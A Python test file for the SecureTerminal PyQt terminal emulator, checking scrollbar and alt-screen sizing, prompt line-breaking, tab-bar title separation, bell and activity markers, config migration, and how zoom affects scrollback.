ok(_cw._alt_screen and not _cw.verticalScrollBar().isVisible(),
   'CLI tab tracks the alt screen, bar still hidden')
ok(_cw._text_area()[0] == _cw_primary,
   'CLI tab keeps the scrollbar width reserved while a program holds the alt screen')
for _ci in range(60):
    feed_output(_cw, ('cli scrollback %03d\r\n' % _ci).encode())
pump(120)
ok(_cw.verticalScrollBar().isVisible(), 'CLI tab shows the bar during the alt screen')
ok(_cw._text_area()[0] == _cw_primary, 'the bar appearing does not change the CLI text width')
_cw.hide()                                       # like a background tab
ok(_cw._text_area()[0] == _cw_primary, 'hiding a tab with a bar does not reserve its width twice')
_cw.shutdown()

# A full-screen program entered in TUI mode is still held after the switch to CLI: the
# view changes, its size must not.
_hw = SecureTerminal(command='/bin/cat', tui=True, mode='box')   # box: long lines do not wrap
_hw.resize(600, 300)
_hw.show()
pump(40)
feed_output(_hw, b'\x1b[?1049h')
pump(60)
_hw_alt = _hw._text_area()[0]
ok(_hw.apply_tui(False), 'the tab switches to CLI while the program is held')
pump(60)
ok(not _hw.verticalScrollBar().isVisible(), 'the held program leaves the CLI bar hidden')
ok(_hw._text_area()[0] == _hw_alt, 'switching a held program to CLI keeps its width')
_hw_cols = _hw._cols
for _hi in range(60):
    feed_output(_hw, ('held output %03d\r\n' % _hi).encode())
pump(120)
ok(_hw.verticalScrollBar().isVisible(), 'enough output shows the CLI bar for the held program')
ok(_hw._text_area()[0] == _hw_alt and _hw._cols == _hw_cols,
   'the bar appearing does not resize the held program')
_hw_rows = _hw._screen.lines
feed_output(_hw, b'x' * 400 + b'\r\n')
pump(120)
ok(_hw.horizontalScrollBar().isVisible(), 'a long line shows the horizontal bar')
_hw.resize(601, 300)                             # any later resize re-reads the size
pump(120)
ok(_hw._screen.lines == _hw_rows,
   'the horizontal bar does not take a row from the held program')
_hw.shutdown()

# --- a genuine input key re-arms tail-follow (konsole: typing snaps to bottom) --
# In a primary-grid TUI with real scrollback, scrolling up clears _tui_follow so the
# view stops chasing new output. A keystroke must RE-ARM it so the next redraw snaps
# back to the bottom -- matching konsole. Pre-fix nothing re-armed it, so typing while
# scrolled up left the view stranded at the top.
if tui_available():
    _kf = SecureTerminal(command='/bin/cat', tui=True)
    _kf.resize(500, 300)
    _kf.show()
    pump(50)
    for _i in range(_kf._screen.lines * 3):      # real scrollback -> AsNeeded, scrollable
        feed_output(_kf, ('follow line %03d\r\n' % _i).encode())
    pump(120)
    _kbar = _kf.verticalScrollBar()
    _kbar.setValue(_kbar.minimum())              # the user scrolls UP to the top
    pump(30)
    ok(not _kf._tui_follow,
       'scrolling up clears tail-follow (the view stops chasing new output)')
    key(_kf, Qt.Key.Key_A, text='a')             # a genuine input keystroke
    ok(_kf._tui_follow,
       'a genuine input key re-arms tail-follow (typing snaps back to the bottom)')
    feed_output(_kf, b'echoed after keypress\r\n')   # the child's redraw
    pump(120)
    ok(_kbar.value() == _kbar.maximum(),
       'after the keypress the next render pins the view to the bottom (konsole parity)')
    _kf.shutdown()

# TUI clean-prompt-after-no-final-newline: mirror of the CLI feed_line_edits nicety
# (_feed_prompt_aware). When a command's output lacks a trailing newline and the
# shell's bracketed-paste prompt follows (bash order), break the un-terminated line
# so the prompt starts on its own row instead of gluing on. Guarded exactly like CLI.
_PS2004 = b'\x1b[?2004h'


def _prompt_lines_of(w):
    # Preserve INTERIOR blank rows: an injected spurious blank line before the prompt
    # is the exact bug the "no spurious blank row" assertions guard, so filtering all
    # blanks (the old 'if ln.strip()') made them vacuous. Drop only the trailing empty
    # rows from the grid tail / final newline, keeping any blank between content rows.
    lines = [ln.rstrip() for ln in w.transcript_text().split('\n')]
    while lines and lines[-1] == '':
        lines.pop()
    return lines


def _tui_prompt_lines(feeds):
    w = SecureTerminal(command='/bin/cat', tui=True, mode='show')
    w.resize(700, 300)
    w.show()
    for f in feeds:
        feed_output(w, f)
    return w, _prompt_lines_of(w)


# bash order, mid-line: the prompt breaks onto its own row; the no-final-newline flag
# rides the pyte ROW (drives the left gutter), never inline text -- so the copyable
# transcript holds ONLY the command output, and the un-terminated row is flagged.
# CANARY: pre-fix TUI merged them ('tail-no-newlineuser@host:~$').
_pw1, _pl1 = _tui_prompt_lines([b'tail-no-newline', _PS2004 + b'user@host:~$ '])
ok(_pl1[-2:] == ['tail-no-newline', 'user@host:~$'],
   'TUI: an un-terminated last line breaks so the prompt starts on its own row (no inline marker)')
ok(getattr(_pw1._screen.buffer[0], 'no_newline', False),
   'TUI: the un-terminated OUTPUT row (row 0) carries the no_newline flag for the gutter')
ok(not getattr(_pw1._screen.buffer[1], 'no_newline', False),
   'TUI: the PROMPT row (row 1) is NOT flagged (marker is on the output, not the prompt)')
_pw1.shutdown()
# column 0 (output ended WITH a newline): no spurious blank row before the prompt.
_pw2, _pl2 = _tui_prompt_lines([b'lineA\r\nlineB\r\n', _PS2004 + b'user@host:~$ '])
ok(_pl2[-3:] == ['lineA', 'lineB', 'user@host:~$'],
   'TUI: a prompt at column 0 is not preceded by a spurious blank row')
_pw2.shutdown()
# zsh order: the marker trails the prompt (nothing printable follows) -> no break.
_pw3, _pl3 = _tui_prompt_lines([b'zsh-tail-no-nl', _PS2004])
ok(_pl3[-1:] == ['zsh-tail-no-nl'],
   'TUI: a bare prompt-start (zsh order, no printable after) does not break the line')
_pw3.shutdown()
# no prompt-start in the stream -> the plain feed path (early return).
_pw4, _pl4 = _tui_prompt_lines([b'plain-output-no-marker\r\n'])
ok(_pl4[-1:] == ['plain-output-no-marker'],
   'TUI: a stream carrying no prompt-start feeds plainly')
_pw4.shutdown()
# line filled to the EXACT grid width: pyte wraps the prompt itself (cursor at the
# pending-wrap column), so no injected break -- exercises the width guard.
_pw5 = SecureTerminal(command='/bin/cat', tui=True, mode='show')
_pw5.resize(700, 300)
_pw5.show()
feed_output(_pw5, b'W' * _pw5._screen.columns)
feed_output(_pw5, _PS2004 + b'p$ ')
_pl5 = _prompt_lines_of(_pw5)
# At the pending-wrap column an injected break would merge invisibly with the natural
# wrap (no blank row), so the observable signal is the no_newline ROW flag the break
# path stamps: on correct code the width guard suppresses it, so row 0 stays unflagged.
ok(_pl5[-1:] == ['p$']
   and not getattr(_pw5._screen.buffer[0], 'no_newline', False),
   'TUI: a width-filled line + prompt renders with no injected break (row 0 unflagged)')
_pw5.shutdown()
# alt screen active: a full-screen program owns the rows -> the break never applies.
_pw6 = SecureTerminal(command='/bin/cat', tui=True, mode='show')
_pw6.resize(700, 300)
_pw6.show()
feed_output(_pw6, b'\x1b[?1049h')            # enter the alternate screen
feed_output(_pw6, b'alt-tail')               # mid-line on the alt screen
feed_output(_pw6, _PS2004 + b'p$ ')          # prompt-start while alt is active
_pl6 = _prompt_lines_of(_pw6)
ok(_pw6._alt_saved is not None and _pl6[-1:] == ['alt-tailp$'],
   'TUI: on the alt screen the primary-line break is skipped (prompt stays inline, no split)')
_pw6.shutdown()


# Earlier tests in this file persisted osc_title=false into the SHARED temp config
# (set_allow_title(False), _apply_global with osc:false); the fresh MainWindow in the
# dev624 block below reads that config, so restore the shipped osc defaults first or its
# "osc_title / two-line / allow_title default ON" assertions read the leaked-off value.
win._osc_defaults['osc_title'] = True
win._osc_defaults['osc_notify'] = False
win._default_allow_title = True
win._persist()

# --- two-line trust tab bar + bell 'tab' marker channel (dev624) ---------------
# Line 1 is app-controlled (trusted); the program-set OSC title is quarantined on
# line 2. A per-tab bell marker rides the same bar. osc_title + the 'tab' bell
# channel now default ON.
from secure_terminal.main import SecureTabBar as _STB          # noqa: E402

_tbw = MainWindow()
_tbw.new_tab(command='/bin/cat')
pump(30)
_bar = _tbw.tabs.tabBar()
ok(isinstance(_bar, _STB), 'the tab bar is a SecureTabBar')
ok('tab' in SecureTerminal.BELL_CHANNELS, "'tab' is a registered bell channel")

# defaults: osc_title ON (two-line band reserved) + bell 'tab' marker ON
ok(_tbw._osc_defaults.get('osc_title') is True, 'osc_title defaults ON')
ok(_bar.two_line() is True, 'the two-line band is reserved by default (titles on)')
ok(_tbw._default_allow_title is True, 'the legacy allow_title aggregate is ON by default')
eq(_tbw._default_bell, {'tab'}, "bell defaults to the 'tab' marker channel")
ok(_tbw.current().bell_enabled('tab'), "a new tab has the 'tab' bell channel on")

# line 1 = trusted (cwd/user); line 2 = the UNTRUSTED program title, quarantined
_t0 = _tbw.current()
_i0 = _tbw.tabs.indexOf(_t0)
_t0.cwd_basename = lambda: 'proj'
_tbw._prog_titles[_t0] = 'npm run build'
_tbw._refresh_tab_label(_t0)
eq(_bar.tab_lines(_i0)['label'], 'proj', 'line 1 is the cwd basename, not the program title')
eq(_bar.tab_lines(_i0)['ptitle'], 'npm run build', 'line 2 shows the untrusted program title')
eq(_tbw.tabs.tabText(_i0), 'proj', 'setTabText carries only the trusted label')
_tbw._user_titles[_t0] = 'mine'
_tbw._refresh_tab_label(_t0)
eq(_bar.tab_lines(_i0)['label'], 'mine', 'a user rename is the trusted line-1 label')
eq(_bar.tab_lines(_i0)['ptitle'], 'npm run build', 'the program title stays quarantined on line 2')

# line 2 hidden when the tab does not allow titles
_t0.apply_osc('osc_title', False)
_tbw._refresh_tab_label(_t0)
eq(_bar.tab_lines(_i0)['ptitle'], '', 'line 2 is hidden when the tab disallows titles')
_t0.apply_osc('osc_title', True)
_tbw._refresh_tab_label(_t0)

# the tab colour is the left accent bar (the number-icon swatch is gone)
_tbw.set_tab_color(_i0, QColor('#3b82f6'))
eq(_bar.tab_lines(_i0)['accent'], '#3b82f6', 'the tab colour is the bar accent')
_tbw.set_tab_color(_i0, None)
ok(_bar.tab_lines(_i0)['accent'] is None, 'clearing the colour clears the accent')

# tabSizeHint grows for the second line; set_two_line no-op branch when unchanged
_h2 = _bar.tabSizeHint(_i0).height()
_bar.set_two_line(True)                        # already True -> no-op branch
_bar.set_two_line(False)
_h1 = _bar.tabSizeHint(_i0).height()
ok(_h2 > _h1, 'a two-line tab is taller than a one-line tab')
_bar.set_two_line(True)

# bell marker: a background tab that rings is marked; the focused tab is not; focus clears
_tbw.new_tab(command='/bin/cat')
pump(30)
_t1 = _tbw.current()
_i1 = _tbw.tabs.indexOf(_t1)
ok(_tbw.tabs.currentWidget() is _t1, 'the second tab is focused')
_t0.apply_bell({'tab'}); _t0._last_bell = 0    # bypass the 200ms throttle for the test
_t0._ring()
ok(_bar.has_bell(_i0), 'a background tab that rings gets a bell marker')
_t1.apply_bell({'tab'}); _t1._last_bell = 0
_t1._ring()
ok(not _bar.has_bell(_i1), 'a bell on the focused tab is not marked')
_tbw.tabs.setCurrentIndex(_i0)
pump(10)
ok(not _bar.has_bell(_i0), 'focusing a marked tab clears its bell marker')

# flood safety: many rings coalesce to ONE standing marker
_tbw.tabs.setCurrentIndex(_i1)
for _ in range(20):
    _t0._last_bell = 0
    _t0._ring()
ok(_bar.has_bell(_i0), 'a BEL flood leaves exactly one standing marker')

# only the 'tab' channel emits bell_tab. Baseline is taken BEFORE both rings: a
# visual-only ring must leave the count UNCHANGED (else the 'tab' assertion would
# pass vacuously even if 'visual' wrongly emitted), and the 'tab' ring must add one.
_seen = []
_t0.bell_tab.connect(lambda: _seen.append(1))
_n0 = len(_seen)
_t0.apply_bell({'visual'}); _t0._last_bell = 0; _t0._ring()
ok(len(_seen) == _n0, "a visual-only bell does NOT emit bell_tab")
_t0.apply_bell({'tab'}); _t0._last_bell = 0; _t0._ring()
ok(len(_seen) == _n0 + 1, "only the 'tab' bell channel emits bell_tab")

# (the 'tab' channel's user-facing toggle + its global off-switch live in the Global
# Settings dialog; that surface + the default-on are covered in test_mainwin.)

# the pulse decays over a bounded number of frames, then the marker holds static
_bar.mark_bell(_i0)
_bar._pulse.stop()                             # drive the frames deterministically
for _ in range(_STB._PULSE_TICKS + 2):
    _bar._tick_pulse()
ok(_bar.has_bell(_i0), 'the marker holds static after the bounded pulse decays')
ok(not _bar._pulse.isActive(), 'the pulse timer stops once no tab is pulsing')

# activity marker: output on a BACKGROUND tab marks it (a calm static dot); output on the
# focused tab does not; focusing clears it. Independent of the bell marker.
_tbw.tabs.setCurrentIndex(_i1)                  # focus tab 1 -> tab 0 is background
pump(10)
_bar.clear_bell(_i0); _bar.clear_activity(_i0); _bar.clear_activity(_i1)
feed_output(_t0, b'background output\r\n')       # real read path -> activity.emit
ok(_bar.has_activity(_i0), 'a background tab that produces output gets an activity marker')
feed_output(_t1, b'foreground output\r\n')
ok(not _bar.has_activity(_i1), 'output on the FOCUSED tab is not marked as activity')
_tbw.tabs.setCurrentIndex(_i0)
pump(10)
ok(not _bar.has_activity(_i0), 'focusing a tab clears its activity marker')
eq(_bar.tab_lines(_i0)['activity'], False, 'tab_lines reports the cleared activity state')
# fired per chunk, but mark_activity is idempotent (the second mark is a no-op)
_tbw.tabs.setCurrentIndex(_i1)
pump(10)
_bar.clear_activity(_i0)
feed_output(_t0, b'chunk one\r\n')
ok(_bar.has_activity(_i0), 'the first background chunk marks the tab')
_bar.mark_activity(_i0)                          # already marked -> early-return no-op
ok(_bar.has_activity(_i0) and _bar.tab_lines(_i0)['activity'] is True,
   'a re-mark on an already-marked tab is an idempotent no-op')
# activity and bell are INDEPENDENT states (distinct glyphs on the same tab)
_t0.apply_bell({'tab'}); _t0._last_bell = 0; _t0._ring()
ok(_bar.has_bell(_i0) and _bar.has_activity(_i0),
   'a background tab can carry both a bell and an activity marker')
# clear_activity on a not-marked tab / mark on a bad index are safe no-ops
_bar.clear_activity(_i1)                          # not marked -> early-return
_ai_bad = _bar.count() + 5
_bar.mark_activity(_ai_bad); _bar.clear_activity(_ai_bad)
ok(_bar.has_activity(_ai_bad) is False, 'has_activity on a bad index is False')

# paintEvent + the trusted glyphs render without error, both themes, with a marker
# and a quarantined title present (forces the full paint path)
_tbw._prog_titles[_t0] = 'a program title'
_tbw._refresh_tab_label(_t0)
_bar.mark_bell(_i0)
_bar.mark_activity(_i0)                          # both glyphs paint (bell + activity dot)
_bar.set_theme(_bar._dark)                      # no-op branch (same value)
_tbw.set_tab_color(_i0, QColor('#8b5cf6'))      # coloured tab -> paint hits the accent branch
for _dark in (False, True):
    _bar.set_theme(_dark)
    _pm = _bar.grab()
    ok(not _pm.isNull(),
       'the tab bar paints in the %s theme' % ('dark' if _dark else 'light'))

# out-of-range indices are safe no-ops / defaults (guard branches)
_bad = _bar.count() + 5
_bar.set_accent(_bad, '#fff'); _bar.set_ptitle(_bad, 'x')
_bar.mark_bell(_bad); _bar.clear_bell(_bad)
ok(_bar.has_bell(_bad) is False, 'has_bell on a bad index is False')
eq(_bar.tab_lines(_bad),
   {'label': '', 'ptitle': '', 'bell': False, 'accent': None, 'activity': False},
   'tab_lines on a bad index returns the empty default')

_bar._pulse.stop()
_tbw.close(); _tbw.deleteLater(); APP.processEvents()


# --- fix-forward: SecureTabBar / osc_title review findings (dev624) -------------
from secure_terminal import settings as _settings              # noqa: E402
from PyQt6.QtWidgets import QTabBar as _QTabBar                 # noqa: E402
from PyQt6.QtGui import QFont as _QF, QFontMetrics as _QFM      # noqa: E402

# #1 SECURITY: an explicit legacy allow_title=false must SURVIVE the osc_title
# default-on flip -- a config predating the granular keys must not silently
# re-enable titles/notifications. allow_title=true still seeds on; both absent ->
# the shipped registry default (on).
_orig_load = _settings.load


def _win_with_cfg(_d):
    _settings.load = lambda: _settings.Config(_d)
    try:
        return MainWindow(is_primary=False)
    finally:
        _settings.load = _orig_load


_wff = _win_with_cfg({'allow_title': 'false'})     # legacy disable, no granular key
ok(_wff._osc_defaults['osc_title'] is False and _wff._osc_defaults['osc_notify'] is False,
   'an explicit legacy allow_title=false is honored despite the osc_title default flip')
_wff.close(); _wff.deleteLater(); APP.processEvents()
_wft = _win_with_cfg({'allow_title': 'true'})
ok(_wft._osc_defaults['osc_title'] is True,
   'an explicit legacy allow_title=true still seeds osc_title on')
_wft.close(); _wft.deleteLater(); APP.processEvents()
_wfd = _win_with_cfg({})                            # nothing set -> registry default
ok(_wfd._osc_defaults['osc_title'] is True,
   'a fresh config takes the shipped osc_title default (on)')
_wfd.close(); _wfd.deleteLater(); APP.processEvents()

_ffw = MainWindow(is_primary=False)
_ffw.new_tab(command='/bin/cat')
pump(30)
_fft = _ffw.current()
_ffi = _ffw.tabs.indexOf(_fft)
_fbar = _ffw.tabs.tabBar()

# #4: '/title off' (set_allow_title False) drops a still-showing program title from
# the line-2 band AT ONCE, not at some later unrelated refresh (a stale, possibly
# spoofed title must not linger after the user disables it).
_fft.apply_osc('osc_title', True)
_ffw._prog_titles[_fft] = 'ATTACK title'
_ffw._refresh_tab_label(_fft)
eq(_fbar.tab_lines(_ffi)['ptitle'], 'ATTACK title', 'title shows on line 2 while allowed')
_ffw.set_allow_title(False)
eq(_fbar.tab_lines(_ffi)['ptitle'], '', "'/title off' clears the line-2 title immediately")

# A: tabSizeHint must reserve everything _paint_content draws around the label, or a short
# label elides ('shell' -> '1  s...'): the number prefix ("N  ") + accent + lock glyph, the
# label's DemiBold width (super() measured the bare tabText in REGULAR; the label paints in
# DemiBold, wider), AND -- left of the close button -- _RESERVED_MARKERS marker slot(s) (so a
# busy session tab's short name is not squeezed). Canary: drop any term from tabSizeHint and the
# delta no longer matches (the pre-fix code omitted the markers + DemiBold excess -> elision).
_ffw.tabs.setTabText(_ffi, 'shell')
_f1 = _QF(_fbar.font()); _f1.setWeight(_QF.Weight.DemiBold)
_prefix_w = _QFM(_f1).horizontalAdvance('%d  ' % (_ffi + 1))
_label_ff = _fbar.tabText(_ffi)
_demibold_excess = max(0, _QFM(_f1).horizontalAdvance(_label_ff)
                       - _QFM(_fbar.font()).horizontalAdvance(_label_ff))
_markers_w = _STB._RESERVED_MARKERS * (_STB._GLYPH + 4)
_base_w = _QTabBar.tabSizeHint(_fbar, _ffi).width()    # unbound base implementation
_mine_w = _fbar.tabSizeHint(_ffi).width()
eq(_mine_w - _base_w,
   _STB._ACCENT_W + _STB._PAD + _STB._GLYPH + 4 + _prefix_w + _demibold_excess + _markers_w,
   'tabSizeHint reserves prefix + DemiBold label + the reserved marker slot (no short-label elide)')

# B + C: the bell marker actually RENDERS, and does NOT paint under the close button.
# A no-crash grab().isNull() + a geometry-only check cannot catch a marker painted in
# the wrong place, so verify the real pixels differentially: grab with the marker off
# vs on (pulse drained to leave only the STATIC glyph -- the pulse tint covers the whole
# tab, including under the close button, and would mask this), assert the render CHANGED
# (the marker paints), and assert the close-button region is UNCHANGED (marker to its left).
_ffw.tabs.setTabsClosable(True)
pump(10)
_cbtn = _fbar.tabButton(_ffi, _QTabBar.ButtonPosition.RightSide)
_fbar.clear_bell(_ffi)
_img_off = _fbar.grab().toImage()
_fbar.mark_bell(_ffi)
_fbar._pulse.stop()
for _ in range(_STB._PULSE_TICKS + 1):    # drain the pulse -> static marker only
    _fbar._tick_pulse()
_img_on = _fbar.grab().toImage()


def _region_differs(_a, _b, _rect):
    for _x in range(max(0, _rect.left()), min(_a.width(), _rect.right() + 1), 2):
        for _y in range(max(0, _rect.top()), min(_a.height(), _rect.bottom() + 1), 2):
            if _a.pixel(_x, _y) != _b.pixel(_x, _y):
                return True
    return False


ok(_img_off != _img_on, 'the bell marker actually changes the rendered tab (it paints)')
if _cbtn is not None and _cbtn.isVisible():
    ok(not _region_differs(_img_off, _img_on, _cbtn.geometry()),
       'the bell marker does not paint under the close button (reserved to its left)')
_fbar._pulse.stop()
_ffw.close(); _ffw.deleteLater(); APP.processEvents()


# zoom/resize stale-row surfacing (seed #1/#4): a full-screen PRIMARY-buffer app (claude/tmux
# in the normal buffer, cursor at the bottom) that repaints on SIGWINCH. A zoom-in is a height
# SHRINK: resize_preserving_scrollback promotes the clipped top rows into scrollback (correct,
# the xterm rule), so committed scrollback now sits ABOVE the live grid. When the app then
# repaints a SHORTER frame, the live grid must still FILL the viewport (screen==viewport
# invariant) so the promoted old rows stay above the fold -- NOT trimmed to the last non-blank
# row, which would under-fill the viewport and surface the old rows as duplicates/blank bands.
_zr = SecureTerminal(command='/bin/cat', tui=True)
_zr.resize(400, 300); _zr.show(); APP.processEvents()
_zr._tui_grid_size = lambda: (10, 20)
_zr._make_screen()
# Fill all 10 rows with distinct content; cursor ends on the bottom row (no trailing newline).
feed_output(_zr, b'\x1b[H' + b'\r\n'.join(('line%02d' % _i).encode() for _i in range(10)))
_zr._render_tui(); APP.processEvents()
ok(_zr.document().blockCount() == _zr._grid_rows == 10,
   'zoom-setup: a full 10-row canvas is a fixed canvas (no scrollback above)')
# Zoom-in -> 10 rows shrink to 6: cursor at row 9 promotes 4 top rows into scrollback.
_zr._screen.resize_preserving_scrollback(6, 20)
_zr._render_tui(); APP.processEvents()
eq(len(list(_zr._screen.history.top)), 4,
   'zoom-shrink: 4 clipped top rows promoted into scrollback (xterm shrink rule)')
ok(_zr.document().blockCount() > _zr._grid_rows,
   'zoom-shrink: committed scrollback now sits above the live grid')
# The app repaints a SHORTER frame on SIGWINCH: home + clear-screen + two lines.
feed_output(_zr, b'\x1b[H\x1b[2Jnew0\r\nnew1')
_zr._render_tui(); APP.processEvents()
eq(_zr._grid_rows, _zr._screen.lines,
   'zoom: a shorter repaint still fills the viewport (no stale-row surfacing)')
# The viewport (what the user sees following the tail) is the bottom screen.lines blocks of
# the document. It must show ONLY the new frame; the promoted old rows stay ABOVE the fold.
# Without the fix the trimmed grid under-fills, so the viewport tail includes the old rows.
_zr_doc = _zr.toPlainText().split('\n')
_zr_view = _zr_doc[-_zr._screen.lines:]
ok(any('new0' in _l for _l in _zr_view) and any('new1' in _l for _l in _zr_view),
   'zoom: the viewport tail shows the new repainted frame')
ok(not any('line0' in _l for _l in _zr_view),
   'zoom: the viewport tail shows NO promoted old rows (not surfaced as dup/blank)')
ok(any('line00' in _l for _l in _zr_doc[:-_zr._screen.lines]),
   'zoom: the promoted old rows are preserved in scrollback above the fold')
# Re-render idempotence (Oracle A): a COSMETIC re-apply with scrollback above the grid must
# change only styling, never the grid content/structure. A theme toggle and a colors toggle
# must leave the document text and the grid row count byte-identical -- a re-render that
# drops/dupes/blanks rows (the same family as the zoom bug) would change one of them.
_zr_text0 = _zr.toPlainText()
_zr_rows0 = _zr._grid_rows
_zr.apply_theme('dark' if _zr._theme != 'dark' else 'light')
_zr._render_tui(); APP.processEvents()
eq(_zr.toPlainText(), _zr_text0, 'idempotence: a theme toggle preserves grid content exactly')
eq(_zr._grid_rows, _zr_rows0, 'idempotence: a theme toggle preserves the grid row count')
_zr.apply_colors(not _zr.colors_enabled())
_zr._render_tui(); APP.processEvents()
eq(_zr.toPlainText(), _zr_text0, 'idempotence: a colors toggle preserves grid content exactly')
eq(_zr._grid_rows, _zr_rows0, 'idempotence: a colors toggle preserves the grid row count')
_zr.shutdown()


# Small-scrollback content-loss guard: with the block cap SMALLER than the viewport (reachable
# only via the raw apply_scrollback API, not the shipped >=1000 choices), the screen==viewport
# full-grid fill must NOT pad trailing blanks that evict the leading non-blank row as Qt prunes
# to the cap. Fall back to the trim so live content survives (codex-found regression).
_small_cap = SecureTerminal(command='/bin/cat', tui=True)
_small_cap.resize(400, 300); _small_cap.show(); APP.processEvents()
_small_cap._tui_grid_size = lambda: (10, 5)           # columns=10, lines=5 (so 6 fed lines scroll)
_small_cap._make_screen()
_small_cap.apply_scrollback(1)                         # raw API: cap (1) smaller than the 5-row viewport
feed_output(_small_cap, b'1\r\n2\r\n3\r\n4\r\n5\r\n6\r\n\x1b[2J\x1b[HVISIBLE')
_small_cap._render_tui(); APP.processEvents()
ok('VISIBLE' in _small_cap.toPlainText(),
   'small-cap: a live non-blank row is not evicted by the full-grid fill (content survives)')
_small_cap.shutdown()


finish('widget2')
